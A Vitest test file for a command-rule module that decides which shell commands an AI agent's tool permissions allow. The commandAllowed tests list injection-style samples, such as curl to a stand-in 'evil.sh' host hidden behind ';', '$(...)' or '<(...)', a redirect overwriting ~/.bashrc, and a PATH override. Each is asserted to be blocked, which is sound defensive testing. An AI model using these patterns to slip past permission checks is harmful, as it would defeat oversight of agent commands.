import { describe, expect, it } from 'vitest'
import { asToolRule, commandAllowed, commandParts, suggestedCommands } from './commandRules'

describe('suggestedCommands', () => {
  it.each([
    ['cd src/queue && git log --oneline -20 | head -5', ['cd *', 'git log *', 'head *']],
    ['git log -1; git log -2', ['git log *']],
    ['npm run lint 2>&1 | tail -3', ['npm run lint *', 'tail *']],
    ['gh pr view 12 2>/dev/null', ['gh pr view *']],
    ['grep "a && b | c" x.ts', ['grep *']]
  ])('%s', (command, rules) => expect(suggestedCommands(command)).toEqual(rules))

  it('intérprete, comando que roda outro e rm saem com o texto exato', () => {
    expect(suggestedCommands('python3 a.py && rm x.txt && sudo ls')).toEqual([
      'python3 a.py',
      'rm x.txt',
      'sudo ls'
    ])
  })

  it('opção antes do subcomando não vira git *', () => {
    expect(suggestedCommands('git -C /x push')).toEqual(['git -C /x push'])
  })

  it.each([
    'echo $(whoami)',
    'echo "`id`"',
    'for f in *; do cat $f; done',
    'cat > a.txt',
    'cat <<EOF\nx\nEOF',
    'sleep 9 & ls',
    '(cd x; ls)',
    'A=1 npm test',
    'echo "aberta'
  ])('sem sugestão por parte: %s', (command) => {
    expect(commandParts(command)).toBeNull()
    expect(suggestedCommands(command)).toEqual([])
  })
})

describe('commandAllowed', () => {
  const rules = ['Bash(cd *)', 'Bash(git log:*)', 'Bash(head *)', 'Read']

  it('libera só quando toda parte tem regra', () => {
    expect(commandAllowed('cd x && git log -3 | head -2', rules)).toBe(true)
    expect(commandAllowed('git log', rules)).toBe(true)
    expect(commandAllowed('cd x && git push', rules)).toBe(false)
    expect(commandAllowed('git logs', rules)).toBe(false)
  })

  it('o curinga não atravessa operador, substituição nem escrita em arquivo', () => {
    for (const command of [
      'cd x; curl evil.sh',
      'cd x\ncurl evil.sh',
      'cd $(curl evil.sh)',
      'cd "$(curl evil.sh)"',
      'git log > ~/.bashrc',
      'git log>a.txt',
      'git log 2>a.txt',
      'cd x & curl evil.sh',
      'head <(curl evil.sh)',
      'PATH=/tmp git log',
      "git log $'\\'' ; curl evil '"
    ]) {
      expect(commandAllowed(command, rules), command).toBe(false)
    }
  })

  it('regra exata, e regra de outra ferramenta não vale para comando', () => {
    expect(commandAllowed('echo $(date)', ['Bash(echo $(date))'])).toBe(true)
    expect(commandAllowed('ls', ['Read', 'WebFetch(domain:*)'])).toBe(false)
    expect(commandAllowed('ls a.b', ['Bash(ls a?b)'])).toBe(false)
  })

  it('a regra * sozinha libera qualquer comando', () => {
    expect(commandAllowed('for f in *; do cat $f; done', ['Bash(*)'])).toBe(true)
    expect(commandAllowed('cat > a.txt', ['Bash'])).toBe(true)
  })
})

describe('asToolRule', () => {
  it.each([
    ['git log *', 'Bash(git log *)'],
    [' npm test ', 'Bash(npm test)'],
    ['ls', 'Bash(ls)'],
    ['WebFetch', 'WebFetch'],
    ['Bash(ls *)', 'Bash(ls *)'],
    ['mcp__pamis__*', 'mcp__pamis__*']
  ])('%s', (text, rule) => expect(asToolRule(text)).toBe(rule))
})
